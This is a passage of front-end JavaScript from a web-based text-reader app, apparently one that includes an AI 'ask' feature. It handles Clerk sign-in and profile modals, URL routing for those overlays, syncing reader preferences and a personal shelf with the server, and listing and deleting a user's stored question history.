            settleAuthSlot();

            if (syncedPrefsUserId !== userId) {
                syncedPrefsUserId = userId;
                await loadPrefsFromServerIfSignedIn();
                void loadAskHistory();
                // The initial hydrateRoute() call can run before Clerk has
                // a session (main.js's module hydrate fires on
                // DOMContentLoaded, ahead of Clerk's own async init), so a
                // page loaded directly on an /answer/<id> link needs a retry here
                // once sign-in actually completes.
                const route = window.ShelahRouter?.readRoute();
                if (route?.chat) {
                    void hydrateChatId(route.chat);
                }
            }
        }

        function showSignedOutAuthUi(wasSignedIn) {
            signInBtn?.classList.remove('hidden');
            authControls.style.display = '';
            userProfileMenuContainer?.classList.add('hidden');
            settleAuthSlot();
            closeUserProfileMenu();
            syncedPrefsUserId = null;
            // A page loaded on an /answer/<id> link signed out: Clerk has
            // now settled with nobody, so the link is tried with the
            // device cookie alone (see hydrateChatId). Once per change of
            // who is signed in, not on every Clerk event.
            if (wasSignedIn !== false) {
                const chatRoute = window.ShelahRouter?.readRoute();
                if (chatRoute?.chat) void hydrateChatId(chatRoute.chat);
            }
            // Hide and clear history when signed out
            const histSec = document.getElementById('askHistorySection');
            if (histSec) histSec.classList.add('hidden');
            const histList = document.getElementById('askHistoryList');
            if (histList) histList.innerHTML = '';
        }

        async function refreshAuthUi() {
            if (!authControls) return;
            if (!isClerkConfigured()) {
                settleAuthSlot({ hide: true });
                return;
            }

            authControls.classList.remove('hidden');
            authControls.classList.add('flex');

            const user = window.Clerk?.user || null;
            const email = user?.primaryEmailAddress?.emailAddress || user?.emailAddresses?.[0]?.emailAddress || '';
            const displayName = user?.firstName || user?.username || email || '';
            const userId = user?.id || null;
            const wasSignedIn = lastAuthSignedIn;
            lastAuthSignedIn = Boolean(user);

            if (user) await showSignedInAuthUi(displayName, userId);
            else showSignedOutAuthUi(wasSignedIn);
            document.dispatchEvent(new CustomEvent('shelah:auth-changed', { detail: { signedIn: Boolean(user) } }));
        }

        // Clerk will never report anyone (it failed to load): an /answer/<id>
        // link that was waiting on it is tried with the device cookie alone.
        function settleSavedLinkWithoutClerk() {
            const route = window.ShelahRouter?.readRoute();
            if (route?.chat) void hydrateChatId(route.chat, { settled: true });
        }

        async function initClerkAuth() {
            if (!isClerkConfigured()) return;
            if (!window.Clerk) {
                console.warn('Clerk script did not load.');
                settleClerkLoaded(false);
                settleAuthSlot({ hide: true });
                settleSavedLinkWithoutClerk();
                return;
            }

            try {
                const publishableKey = String(window.APP_CLERK?.publishableKey || '').trim();
                if (!publishableKey) {
                    console.warn('Clerk publishable key is missing.');
                    settleClerkLoaded(false);
                    settleAuthSlot({ hide: true });
                    settleSavedLinkWithoutClerk();
                    return;
                }

                await window.Clerk.load({
                    publishableKey,
                    localization: await window.ShelahClerkLocalization?.load(),
                    appearance: window.ShelahClerkAppearance?.(),
                    // Clerk 6 ships its sign-in UI as @clerk/ui (loaded before
                    // clerk-js by ShelahLibs); without it every modal throws.
                    ui: window.__internal_ClerkUICtor ? { ClerkUI: window.__internal_ClerkUICtor } : undefined,
                    // Where Clerk sends someone it cannot place from a redirect_url
                    // (the same fields as the Dashboard's "after sign-in/up fallback").
                    signInFallbackRedirectUrl: `${window.location.origin}/`,
                    signUpFallbackRedirectUrl: `${window.location.origin}/`,
                    // Without these Clerk finishes a sign-in with a full page load of
                    // the URL it was given, which raced the in-page close below and
                    // left the signed-in UI stale until a manual reload.
                    routerPush: (to) => clerkNavigate(to),
                    routerReplace: (to) => clerkNavigate(to, { replace: true }),
                });
                settleClerkLoaded(true);
                window.Clerk.addListener(async () => {
                    await refreshAuthUi();
                    await handleAuthRouteIntent();
                });
                await refreshAuthUi();
                await handleAuthRouteIntent();
            } catch (err) {
                console.error('Failed to initialize Clerk:', err);
                settleClerkLoaded(false);
                settleAuthSlot({ hide: true });
                settleSavedLinkWithoutClerk();
            }
        }

        async function authHeaders(baseHeaders = {}) {
            // Clerk is on its way (a signed-in visit): the request that asked
            // waits a moment for the session rather than going out as a guest.
            if (clerkStart && isClerkConfigured() && !window.Clerk?.loaded) {
                await Promise.race([clerkLoaded, new Promise((resolve) => setTimeout(resolve, 4000))]);
            }
            if (!isClerkConfigured() || !window.Clerk?.session) {
                return baseHeaders;
            }
            try {
                let token = await window.Clerk.session.getToken();
                if (!token) {
                    token = await window.Clerk.session.getToken({ skipCache: true });
                }
                if (!token) return baseHeaders;
                return {
                    ...baseHeaders,
                    Authorization: `Bearer ${token}`,
                };
            } catch {
                return baseHeaders;
            }
        }

        // Sign-in and the profile are URL overlays like the calendar: opening
        // one pushes `/signin` (or `/profile`) over the page, closing the
        // Clerk modal steps back off it, and Back/Forward close and reopen it
        // (syncAuthRoute). Clerk has no close event, so the modal's backdrop
        // leaving the DOM is the signal.
        const CLERK_MODAL_SELECTOR = '.cl-modalBackdrop';
        const CLERK_MODAL_WAIT_MS = 10000;
        const WINDOW_PAGES = new Set(['signin', 'signup']); // the pages that are a sign-in/up window itself
        let authModal = null; // { page, kind: 'signin' | 'signup' | 'profile', observer, timer }
        let authLeaving = false;

        // A legal page's Sign In (legal_scripts.html) goes to /signin with its
        // own path saved. Closing the modal on that /signin returns there
        // instead of to the home page. Only a /signin load reads it, and it
        // stays saved until used so an OAuth round trip back to /signin keeps it.
        const AUTH_RETURN_KEY = 'shelah:authReturn';
        const AUTH_RETURN_MAX_AGE_MS = 10 * 60 * 1000;
        let authReturnPath = (() => {
            try {
                const raw = sessionStorage.getItem(AUTH_RETURN_KEY);
                if (!raw) return null;
                if (trimTrailingSlashes(window.location.pathname) !== '/signin') {
                    sessionStorage.removeItem(AUTH_RETURN_KEY);
                    return null;
                }
                const saved = JSON.parse(raw);
                const fresh = Date.now() - Number(saved?.at) < AUTH_RETURN_MAX_AGE_MS;
                return fresh && /^\/[a-z][a-z-]*$/.test(saved?.path || '') ? saved.path : null;
            } catch {
                return null;
            }
        })();

        // The page as it is under the account overlay: where Clerk sends the user
        // once signed in (never the /signin URL itself, which is only a window).
        function authRedirectUrl() {
            if (authReturnPath) return `${window.location.origin}${authReturnPath}`;
            const router = window.ShelahRouter;
            if (!router) return `${window.location.origin}/`;
            const route = { ...router.readRoute() };
            delete route.auth;
            return `${window.location.origin}${router.routeUrl(route, window.location.pathname)}`;
        }

        // Clerk's own navigation (after sign-in, sign-up or sign-out) stays in the
        // page: the app's router when it owns the path, a normal load otherwise.
        function isModifiedClick(event) {
            return event.button !== 0 || event.metaKey || event.ctrlKey || event.shiftKey || event.altKey;
        }

        function clerkNavigate(to, { replace = false } = {}) {
            const target = new URL(to, window.location.origin);
            if (target.origin === window.location.origin) {
                const path = `${target.pathname}${target.search}`;
                const under = new URL(authRedirectUrl());
                // Already the page under the overlay: step back to it rather than
                // stacking a duplicate entry on top of the /signin one.
                if (currentAuthPage() && path === `${under.pathname}${under.search}`) {
                    leaveAuthRoute();
                    return;
                }
                if (window.ShelahRouter?.pushPath(`${path}${target.hash}`, { replace })) return;
            }
            if (replace) window.location.replace(target.href);
            else window.location.assign(target.href);
        }

        function stopWatchingAuthModal() {
            if (!authModal) return;
            authModal.observer.disconnect();
            clearTimeout(authModal.timer);
            authModal = null;
        }

        const AUTH_DIALOG_NAMES = {
            signin: 'shell.auth_dialog_sign_in',
            signup: 'shell.auth_dialog_sign_up',
            profile: 'shell.auth_dialog_account',
        };

        // Clerk's modal is a role="dialog" with no name, so a screen reader
        // announced only "dialog" (axe aria-dialog-name). It is named by its
        // own visible title, so the name follows a switch to sign-up or a
        // language change; until a title renders, by what was opened.
        function nameAuthDialog(kind) {
            const dialog = document.querySelector('.cl-modalContent[role="dialog"]');
            if (!dialog) return;
            const title = dialog.querySelector('.cl-headerTitle');
            if (title) {
                title.id ||= 'clerkDialogTitle';
                dialog.removeAttribute('aria-label');
                if (dialog.getAttribute('aria-labelledby') !== title.id) dialog.setAttribute('aria-labelledby', title.id);
                return;
            }
            const name = t(AUTH_DIALOG_NAMES[kind] || AUTH_DIALOG_NAMES.signin);
            if (dialog.getAttribute('aria-label') !== name) dialog.setAttribute('aria-label', name);
        }

        function watchAuthModal(page, kind) {
            stopWatchingAuthModal();
            let seen = Boolean(document.querySelector(CLERK_MODAL_SELECTOR));
            const observer = new MutationObserver(() => {
                if (document.querySelector(CLERK_MODAL_SELECTOR)) {
                    seen = true;
                    nameAuthDialog(kind);
                    clearTimeout(watch.timer);
                } else if (seen) {
                    onAuthModalClosed(watch);
                }
            });
            const watch = { page, kind, observer, timer: 0 };
            // A modal that never renders (Clerk failed to load a component)
            // stops being watched; the URL is left as it is.
            watch.timer = setTimeout(() => { if (!seen && authModal === watch) stopWatchingAuthModal(); }, CLERK_MODAL_WAIT_MS);
            observer.observe(document.body, { childList: true, subtree: true });
            authModal = watch;
        }

        function onAuthModalClosed(watch) {
            if (authModal !== watch) return;
            stopWatchingAuthModal();
            // /profile asked for a sign-in first: once signed in, the profile
            // it named opens in its place.
            if (watch.kind !== 'profile' && !WINDOW_PAGES.has(watch.page) && window.Clerk?.user && currentAuthPage() === watch.page) {
                void showAuthModal(watch.page);
                return;
            }
            leaveAuthRoute();
        }

        // Takes `auth` off the URL once: Back off the entry the app pushed,
        // or in place on a cold-loaded /signin. `authLeaving` holds until that
        // Back's popstate lands, so a second caller can't step back twice.
        function leaveAuthRoute() {
            if (authLeaving || !currentAuthPage()) return;
            stopWatchingAuthModal();
            if (authReturnPath) {
                const path = authReturnPath;
                authReturnPath = null;
                try { sessionStorage.removeItem(AUTH_RETURN_KEY); } catch { /* storage blocked */ }
                authLeaving = true;
                window.location.replace(path);
                return;
            }
            const how = window.ShelahRouter?.closeOverlay('auth', { auth: null });
            if (how === 'back') {
                authLeaving = true;
                window.addEventListener('popstate', () => { authLeaving = false; }, { once: true });
            }
        }

        function closeAuthModal() {
            const kind = authModal?.kind;
            stopWatchingAuthModal();
            try {
                if (kind === 'signin') window.Clerk?.closeSignIn?.();
                else if (kind === 'signup') window.Clerk?.closeSignUp?.();
                else if (kind === 'profile') window.Clerk?.closeUserProfile?.();
            } catch {
                // Clerk already closed it.
            }
        }

        // Opens the modal `page` names. Idempotent: Clerk's listener and
        // hydrateRoute both call it, and an open modal stays as it is.
        async function showAuthModal(page) {
            if (!window.Clerk) return;
            const signedOutKind = page === 'signup' ? 'signup' : 'signin';
            const kind = WINDOW_PAGES.has(page) || !window.Clerk.user ? signedOutKind : 'profile';
            if (authModal?.page === page && authModal.kind === kind) return;
            if (WINDOW_PAGES.has(page) && window.Clerk.user) {
                // Already signed in (a sign-in just finished, or a stale
                // /signin link): there is nothing to show.
                closeAuthModal();
                leaveAuthRoute();
                return;
            }
            closeUserProfileMenu();
            if (authModal) closeAuthModal();
            // Watched before Clerk is awaited, so a second caller in the
            // meantime sees this modal as open instead of opening another.
            watchAuthModal(page, kind);
            // Back to the page under the overlay after a sign-in, in place or
            // through a redirect (OAuth). A /profile that asked for a sign-in
            // first keeps its own URL so it opens afterwards.
            const returnTo = WINDOW_PAGES.has(page) ? authRedirectUrl() : window.location.href;
            const openSignedOut = (open) => open.call(window.Clerk, {
                fallbackRedirectUrl: returnTo,
                appearance: window.ShelahClerkAppearance?.(),
            });
            try {
                await window.ShelahClerkLocalization?.apply(window.Clerk);
                if (kind === 'signup') {
                    try {
                        await openSignedOut(window.Clerk.openSignUp);
                    } catch (error) {
                        // The sign-in window offers sign-up too. The URL stays,
                        // so closing it is still one step back.
                        console.warn('Unable to open the Clerk sign-up modal:', error);
                        watchAuthModal(page, 'signin');
                        await openSignedOut(window.Clerk.openSignIn);
                    }
                } else if (kind === 'signin') {
                    await openSignedOut(window.Clerk.openSignIn);
                } else {
                    await window.Clerk.openUserProfile({ appearance: window.ShelahClerkAppearance?.() });
                }
            } catch (error) {
                console.warn(`Unable to open the Clerk ${kind} modal:`, error);
                leaveAuthRoute();
            }
        }

        async function openAuthRoute(page) {
            if (!(await ensureClerk())) return;
            const router = window.ShelahRouter;
            if (router && currentAuthPage() !== page) {
                router.pushRoute({ auth: page }, { overlay: 'auth' });
            }
            await showAuthModal(page);
        }

        // The URL's `auth` against the modal on screen, on every route
        // change: Back off /signin closes the modal, Forward onto it reopens
        // it. Before Clerk has loaded, initClerkAuth's handleAuthRouteIntent
        // opens it instead.
        function syncAuthRoute(route) {
            const page = route?.auth || '';
            if (!page) {
                // Left /signin some other way (Back): no longer a return trip.
                authReturnPath = null;
                if (authModal) closeAuthModal();
                return;
            }
            if (window.Clerk?.loaded) void showAuthModal(page);
            else if (!clerkStart) void ensureClerk(); // its init opens the modal the URL names
        }

        async function handleSignIn() {
            await openAuthRoute('signin');
        }

        // "Create free account" in the guest-limit dialog: Clerk's own sign-up
        // modal, back to this same page afterwards. Without Clerk's sign-up
        // (or if it fails to open, see showAuthModal) the sign-in modal offers it too.
        async function handleSignUp() {
            await ensureClerk();
            if (!window.Clerk?.openSignUp) {
                await handleSignIn();
                return;
            }
            await openAuthRoute('signup');
        }

        async function handleSignOut() {
            if (!window.Clerk) return;
            await window.Clerk.signOut();
            await refreshAuthUi();
        }

        async function openClerkUserProfile(intent = 'profile') {
            await openAuthRoute(intent === 'settings' ? 'settings' : 'profile');
        }

        async function handleAuthRouteIntent() {
            const page = currentAuthPage();
            if (!page) return;
            if (!isClerkConfigured() || !window.Clerk) {
                leaveAuthRoute();
                return;
            }
            await showAuthModal(page);
        }

        // ─── CLIENT-SIDE CACHE FOR PRAYERS & COMMUNITIES ─────────────────────
        // The last list drawn, so a language switch can redraw its dates.
        let askHistoryItems = null;

        // The last /api/daily-study answer, so a language switch redraws the
        // rows (labels and titles) without asking again.
        let dailyStudyData = null;

        const textsCache = {
            prayers: {},
            communities: {},
            prayersList: null,
            communitiesList: null,
            parashaQuickLink: null,
            parashaQuickLinkTs: 0,
            parashaRequest: null,
            popularTexts: null,
            popularTextsTs: 0,
        };

        function normalizeShelfShape(value) {
            const base = {
                recent: [],
                bookmarks: [],
                notes: {},
                tracks: { 'Daily Study': [] },
                positions: {},
            };
            if (!value || typeof value !== 'object') return base;

            const recent = Array.isArray(value.recent) ? value.recent : [];
            const bookmarks = Array.isArray(value.bookmarks) ? value.bookmarks : [];
            const notes = value.notes && typeof value.notes === 'object' ? value.notes : {};
            const tracks = value.tracks && typeof value.tracks === 'object' ? value.tracks : { 'Daily Study': [] };
            const positions = value.positions && typeof value.positions === 'object' && !Array.isArray(value.positions) ? value.positions : {};

            if (!Array.isArray(tracks['Daily Study'])) {
                tracks['Daily Study'] = [];
            }

            return {
                recent,
                bookmarks,
                notes,
                tracks,
                positions,
            };
        }

        function getShelfData() {
            try {
                const raw = localStorage.getItem(APP_SHELF_KEY);
                const parsed = raw ? JSON.parse(raw) : null;
                return normalizeShelfShape(parsed);
            } catch {
                return normalizeShelfShape(null);
            }
        }

        function saveShelfData(shelf) {
            localStorage.setItem(APP_SHELF_KEY, JSON.stringify(normalizeShelfShape(shelf)));
            debouncedPushPrefsToServer();
        }

        // Deep-link display overrides (router.js DISPLAY_KEYS). A link like
        // ?text=Genesis.1&layout=hebrew&taamim=0 changes how THIS page looks
        // without rewriting the visitor's own saved preferences:
        // routePrefOverrides remembers each overridden pref's own value, and
        // persistablePrefs() writes that value back in its place. Touching
        // the matching reader control hands the pref back to the visitor
        // (releaseRouteDisplayPref) -- from then on it saves normally.
        const ROUTE_DISPLAY_PREFS = {
            layout: { pref: 'readerLayout', read: (v) => v, write: String },
            vowels: { pref: 'showVowels', read: (v) => v === '1', write: (v) => (v !== false ? '1' : '0') },
            taamim: { pref: 'showCantillation', read: (v) => v === '1', write: (v) => (v !== false ? '1' : '0') },
            translit: { pref: 'transliteration', read: (v) => v === '1', write: (v) => (v ? '1' : '0') },
            size: { pref: 'fontSize', read: Number, write: String },
        };
        let routePrefOverrides = {};

        function persistablePrefs() {
            return { ...appState.prefs, ...routePrefOverrides };
        }

        // Returns true when any reader pref changed, so the caller can
        // re-render once. A key missing from `route` (e.g. after back/forward)
        // restores the visitor's own value.
        function applyRouteDisplayPrefs(route = {}) {
            let changed = false;
            Object.entries(ROUTE_DISPLAY_PREFS).forEach(([routeKey, spec]) => {
                if (route[routeKey] !== undefined) {
                    if (!(spec.pref in routePrefOverrides)) {
                        routePrefOverrides[spec.pref] = appState.prefs[spec.pref];
                    }
                    const value = spec.read(route[routeKey]);
                    if (appState.prefs[spec.pref] !== value) changed = true;
                    appState.prefs[spec.pref] = value;
                } else if (spec.pref in routePrefOverrides) {
                    if (appState.prefs[spec.pref] !== routePrefOverrides[spec.pref]) changed = true;
                    appState.prefs[spec.pref] = routePrefOverrides[spec.pref];
                    delete routePrefOverrides[spec.pref];
                }
            });
            if (route.lang) {
                if (route.lang !== getCurrentLanguage()) toggleLanguage(route.lang, { auto: true, fromRoute: true });
            } else if (languageFromRoute) {
                // Back to an entry without the link's ?lang=: the visitor's own
                // language again, as with the reader keys above.
                toggleLanguage(savedLanguage(), { auto: true });
            }
            // A visitor's own non-English language belongs in the address too
            // (on arrival without it, and on Back to an older entry).
            if (!route.lang) writeLanguageRoute(getCurrentLanguage());
            return changed;
        }

        // The address carries the language on screen: ?lang=<code>, left out
        // for English. Written in place (no history entry) through the router.
        function writeLanguageRoute(lang) {
            const router = window.ShelahRouter;
            if (!router) return;
            const want = lang && lang !== 'en' ? lang : null;
            if ((router.readRoute().lang || null) === want) return;
            router.pushRoute({ lang: want }, { replace: true });
        }

        // The visitor just changed `routeKey`'s setting themselves: it's
        // theirs again (saved normally), and the link's key leaves the
        // address bar.
        function releaseRouteDisplayPref(routeKey) {
            const spec = ROUTE_DISPLAY_PREFS[routeKey];
            if (spec) delete routePrefOverrides[spec.pref];
            const router = window.ShelahRouter;
            if (router?.readRoute()[routeKey] === undefined) return;
            router.pushRoute({ [routeKey]: null }, { replace: true });
        }

        // The address names the content, not how it's displayed (audit U-8):
        // the visitor's own reader settings are never written to it. A key
        // a link brought stays while it still overrides that setting, so a
        // refresh looks the same; anything else is dropped.
        function readerDisplayRoutePatch() {
            const patch = {};
            Object.entries(ROUTE_DISPLAY_PREFS).forEach(([key, spec]) => {
                patch[key] = spec.pref in routePrefOverrides ? spec.write(appState.prefs[spec.pref]) : null;
            });
            return patch;
        }

        function syncReaderDisplayRoute() {
            const router = window.ShelahRouter;
            if (!router || appState.currentView?.type !== 'text') return;
            const route = router.readRoute();
            if (!route.text) return;
            const patch = readerDisplayRoutePatch();
            if (Object.keys(patch).every((key) => (route[key] ?? null) === patch[key])) return;
            router.pushRoute(patch, { replace: true });
        }

        function savePrefs() {
            localStorage.setItem(APP_PREFS_KEY, JSON.stringify(persistablePrefs()));
            debouncedPushPrefsToServer();
        }

        function syncPrefsInputsFromState() {
            readerLayoutSelect.value = appState.prefs.readerLayout;
            readerFontSize.value = String(appState.prefs.fontSize);
            readerLineHeight.value = String(appState.prefs.lineHeight);

            if (transliterationToggle) transliterationToggle.checked = Boolean(appState.prefs.transliteration);
            if (showVowelsToggle) showVowelsToggle.checked = appState.prefs.showVowels !== false;
            if (showCantillationToggle) showCantillationToggle.checked = appState.prefs.showCantillation !== false;
            if (shulModeToggle) shulModeToggle.checked = Boolean(appState.prefs.shulMode);
            if (shulAutoScrollToggle) shulAutoScrollToggle.checked = Boolean(appState.prefs.shulAutoScroll);
            if (shulScrollSpeed) shulScrollSpeed.value = String(appState.prefs.shulScrollSpeed || 28);
            refreshReaderSliderFills();
            updateThemeToggleUi();
        }

        function updateReaderRangeFill(sliderEl) {
            if (!sliderEl) return;
            const min = Number(sliderEl.min || 0);
            const max = Number(sliderEl.max || 100);
            const value = Number(sliderEl.value || min);
            const span = max - min;
            const progress = span > 0 ? ((value - min) / span) * 100 : 0;
            sliderEl.style.setProperty('--range-progress', `${Math.max(0, Math.min(100, progress))}%`);
        }

        function refreshReaderSliderFills() {
            updateReaderRangeFill(readerFontSize);
            updateReaderRangeFill(readerLineHeight);
            updateReaderRangeFill(shulScrollSpeed);
        }

        async function loadPrefsFromServerIfSignedIn() {
            if (!isClerkConfigured() || !window.Clerk?.session || !window.Clerk?.user) {
                return;
            }

            try {
                const headers = await authHeaders();
                const response = await fetch('/api/user/preferences', { headers });
                if (!response.ok) {
                    return;
                }

                const data = await response.json();
                if (!data?.prefs || typeof data.prefs !== 'object') {
                    return;
                }

                appState.prefs = {
                    ...appState.prefs,
                    ...data.prefs,
                    metadataFilters: normalizeMetadataFilters(data.prefs.metadataFilters || appState.prefs.metadataFilters),
                };

                if (data.reading_state && typeof data.reading_state === 'object') {
                    appState.readingState = data.reading_state;
                }

                const incomingShelf = (data.shelf && typeof data.shelf === 'object')
                    ? normalizeShelfShape(data.shelf)
                    : getShelfData();
                const incomingNotes = (data.notes && typeof data.notes === 'object') ? data.notes : {};
                incomingShelf.notes = {
                    ...incomingShelf.notes,
                    ...incomingNotes,
                };
                localStorage.setItem(APP_SHELF_KEY, JSON.stringify(incomingShelf));

                // The server's values are the visitor's own now: re-apply any
                // deep-link display overrides on top of them.
                routePrefOverrides = {};
                applyRouteDisplayPrefs(window.ShelahRouter?.readRoute() || {});

                syncPrefsInputsFromState();

                localStorage.setItem(APP_PREFS_KEY, JSON.stringify(persistablePrefs()));
                applyReaderPreferences();
                applySidebarVisibility();
                applyShulMode();
                renderPersonalShelf();
                updateBookmarkButton();
                window.ShelahState?.announceMinhag?.();
                logReliability('prefs-synced-from-server');
            } catch {
                // Keep local preferences if remote sync is unavailable.
            }
        }

        async function pushPrefsToServer() {
            if (!isClerkConfigured() || !window.Clerk?.session || !window.Clerk?.user) {
                return;
            }

            try {
                const shelf = getShelfData();
                const headers = await authHeaders({ 'Content-Type': 'application/json' });
                await fetch('/api/user/preferences', {
                    method: 'PUT',
                    headers,
                    body: JSON.stringify({
                        prefs: persistablePrefs(),
                        shelf,
                        notes: shelf.notes || {},
                        reading_state: appState.readingState || {},
                    }),
                });
            } catch {
                // Ignore sync errors and continue using local preferences.
            }
        }

        // ── Ask History ────────────────────────────────────────────────────────

        async function loadAskHistory() {
            const section = document.getElementById('askHistorySection');
            const list = document.getElementById('askHistoryList');
            if (!section || !list) return;
            if (!isClerkConfigured() || !window.Clerk?.session || !window.Clerk?.user) return;

            list.innerHTML = `<div class="ai-src-skeleton-line ai-src-skeleton-line--wide mb-1" aria-hidden="true"></div>
                              <div class="ai-src-skeleton-line ai-src-skeleton-line--medium mb-1" aria-hidden="true"></div>
                              <div class="ai-src-skeleton-line" style="width:70%" aria-hidden="true"></div>`;
            section.classList.remove('hidden');

            try {
                const headers = await authHeaders();
                const resp = await fetch('/api/user/history?limit=20', { headers });
                if (!resp.ok) { section.classList.add('hidden'); return; }
                const data = await resp.json();
                renderAskHistory(data.items || []);
            } catch {
                section.classList.add('hidden');
            }
        }

        // Shared by the history-list click handler and hydrateChatId (URL
        // hydration on load/back-forward) so both paths render an answer and
        // update the URL identically. The answer opens in the conversation
        // panel as its first turn (conversation-ui.js showAnswer).
        function openStoredAskAnswer(item, options = {}) {
            if (!item) return;
            window.ShelahConversationUI?.showAnswer(item);
            // A visitor on a shared link didn't ask anything here.
            if (searchInput) searchInput.value = item.public ? '' : questionWithoutQuote(item.question);
            if (!options.fromRoute && item.id) {
                // An entry of its own over the page it opened on, marked so
                // closing the panel steps Back to that page.
                window.ShelahRouter?.pushRoute({ chat: item.id }, options.replace
                    ? { exclusive: true, replace: true }
                    : { exclusive: true, overlay: 'answer' });
            }
        }

        function renderAskHistory(items) {
            const section = document.getElementById('askHistorySection');
            const list = document.getElementById('askHistoryList');
            if (!section || !list) return;
            askHistoryItems = items;

            if (!items.length) {
                section.classList.add('hidden');
                return;
            }

            section.classList.remove('hidden');
            list.innerHTML = items.map((item) => {
                const q = escapeHtml(String(item.question || '').trim().slice(0, 80));
                const date = item.created_at
                    ? new Date(item.created_at).toLocaleDateString(getCurrentLanguage() === 'en' ? undefined : getCurrentLanguage(), { month: 'short', day: 'numeric' })
                    : '';
                const id = escapeHtml(String(item.id || ''));
                return `
                    <div class="ask-history-item group flex items-start gap-1.5" data-id="${id}">
                        <button type="button"
                            class="ask-history-q flex-1 text-start text-xs text-slate-700 hover:text-navy leading-snug py-1 truncate"
                            data-id="${id}"
                            title="${q}">
                            <span class="ask-history-date text-[10px] text-slate-400 block">${date}</span>
                            ${q}
                        </button>
                        <button type="button"
                            class="ask-history-del opacity-0 group-hover:opacity-100 shrink-0"
                            data-id="${id}"
                            aria-label="${escapeHtml(t('shell.delete'))}"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 256 256" width="14" height="14" fill="currentColor" aria-hidden="true"><path d="${PHOSPHOR_PATHS['x']}"/></svg></button>
                    </div>`;
            }).join('');

            list.querySelectorAll('.ask-history-q').forEach((btn) => {
                btn.addEventListener('click', () => {
                    const id = btn.dataset.id;
                    const item = items.find(i => i.id === id);
                    openStoredAskAnswer(item);
                });
            });

            list.querySelectorAll('.ask-history-del').forEach((btn) => {
                btn.addEventListener('click', async () => {
                    const id = btn.dataset.id;
                    if (await deleteAskHistoryEntry(id)) {
                        dropShelfAsk(id);
                        askHistoryPage?.refresh();
                    }
                    await loadAskHistory();
                });
            });
        }

        async function deleteAskHistoryEntry(id) {
            try {
                const headers = await authHeaders();
                const resp = await fetch(`/api/user/history/${encodeURIComponent(id)}`, { method: 'DELETE', headers });
                return resp.ok;
            } catch {
                return false;
            }
        }

        // One stored answer of the caller's: the item, or null when there is
        // none (404: deleted, or not theirs). Other failures throw, so a
        // caller can tell "gone" from "couldn't check".
        async function fetchAskHistoryEntry(id) {
            const headers = await authHeaders();
            const resp = await fetch(`/api/user/history/${encodeURIComponent(id)}`, { headers });
            if (resp.status === 404) return null;
            if (!resp.ok) throw new Error(`history entry ${resp.status}`);
            return resp.json();
        }

        // A page of the caller's history ({ items, next_cursor }); q filters
        // on the question text (backend/routes_user.py get_ask_history).
        /** @param {{ q?: string, cursor?: string, limit?: number }} [options] */
        async function fetchAskHistoryPage({ q = '', cursor = '', limit } = {}) {
            const qs = window.ShelahAskHistory.historyQueryString({ q, cursor, limit });
            const headers = await authHeaders();
            const resp = await fetch(`/api/user/history?${qs}`, { headers });
            if (!resp.ok) throw new Error(`history ${resp.status}`);
            return resp.json();
        }

        function askHistoryAuthState() {
            if (!isClerkConfigured()) return 'unavailable';
            if (!window.Clerk) {
                if (document.readyState === 'loading') return 'pending';
                if (!clerkStart) return clerkFailed ? 'unavailable' : 'signed-out'; // never started: no Clerk cookie
                return 'pending';
            }
            if (window.Clerk.user && window.Clerk.session) return 'signed-in';
            return window.Clerk.loaded ? 'signed-out' : 'pending';
        }

        // Shelf 'ask' entries hold the answer's ask_history id (label = the
        // question), so reopening one shows the stored answer instead of
        // paying for /ask again. Entries saved before that held the question
        // text; they're rewritten here once the answer's id is known.
        function promoteShelfAsk(question, id) {
            const next = window.ShelahAskHistory?.promoteAskEntries(getShelfData(), question, id);
            if (appState.currentView?.type === 'ask'
                && window.ShelahAskHistory?.sameQuestion(appState.currentView.value, question)) {
                appState.currentView = { type: 'ask', value: id, label: appState.currentView.label || question };
                window.ShelahState?.setState({ currentView: appState.currentView });
            }
            if (next) {
                saveShelfData(next);
                renderPersonalShelf();
            }
            updateBookmarkButton();
        }

        function dropShelfAsk(id) {
            const shelf = getShelfData();
            const keep = (item) => !(item?.type === 'ask' && item.value === id);
            if (shelf.recent.every(keep) && shelf.bookmarks.every(keep)) return;
            shelf.recent = shelf.recent.filter(keep);
            shelf.bookmarks = shelf.bookmarks.filter(keep);
            saveShelfData(shelf);
            renderPersonalShelf();
        }

        // ── /history page ──────────────────────────────────────────────────
        // static/js/ask-history.js renders and drives the list; this sets up
        // the reader around it the way displayCommunity() does.
        const _ASK_HISTORY_ICONS = {
            search: phosphorPathMarkup('magnifying-glass'),
            delete: phosphorPathMarkup('trash'),
        };
        let askHistoryPage = null;

        function closeAskHistoryPage() {
            askHistoryPage?.destroy();
            askHistoryPage = null;
        }

        function displayAskHistoryPage(options = {}) {
            if (!window.ShelahAskHistory) return;
            // Back from /answer/<id> lands here: the list, not the answer
            // still open over it.
            // Already showing (back from an answer opened here): keep its
            // search and loaded pages as they were.
            if (askHistoryPage && appState.currentView?.type === 'history'
                && document.getElementById('askHistoryPageRoot')?.isConnected && !reader.classList.contains('hidden')) {
                return;
            }
            // It renders into the reader: a text still loading there stops.
            cancelReaderLoad();
            const title = t('shell.your_questions');
            setCurrentView('history', '1', title, options);
            void swapView(() => {
                closeAskHistoryPage();
                closeMobilePanels();
                closeTextsMenu();
                closeReaderSettingsPanel();
                homeGrid.style.display = 'none';
                finishViewSwap();
                reader.classList.remove('hidden');
                readerTopBar?.classList.add('hidden');
                applySidebarVisibility();
                setReaderSubtitle('');

                document.getElementById('readerTitle').innerText = title;
                window.currentCommunityData = null;
                window.currentPrayerContent = null;
                window.currentPrayerParagraphPairs = [];
                window.currentPrayerName = null;
                window.currentTextPayload = null;
                window.currentTextPayloadChain = [];
                resetInfiniteReaderState(null);
                collapseCommentaryPanel();
                resetSelectionInsights();
                syncReaderSettingsVisibility();
                document.getElementById('readerSources').innerHTML = '';
                sidebarContent.innerHTML = `<p class="text-xs text-slate-500">${t('shell.every_answer_you_get_while_signed')}</p>`;

                // A child of #readerContent, so the page's listeners go away with
                // it the moment another view renders there.
                const content = document.getElementById('readerContent');
                content.innerHTML = '<div id="askHistoryPageRoot"></div>';
                askHistoryPage = window.ShelahAskHistory.createHistoryPage(document.getElementById('askHistoryPageRoot'), {
                    authState: askHistoryAuthState,
                    fetchPage: ({ q, cursor }) => fetchAskHistoryPage({ q, cursor }),
                    deleteEntry: deleteAskHistoryEntry,
                    openEntry: (item) => openStoredAskAnswer(item),
                    signIn: () => { void handleSignIn(); },
                    onDeleted: (id) => {
                        dropShelfAsk(id);
                        void loadAskHistory();
                    },
                    t,
                    escapeHtml,
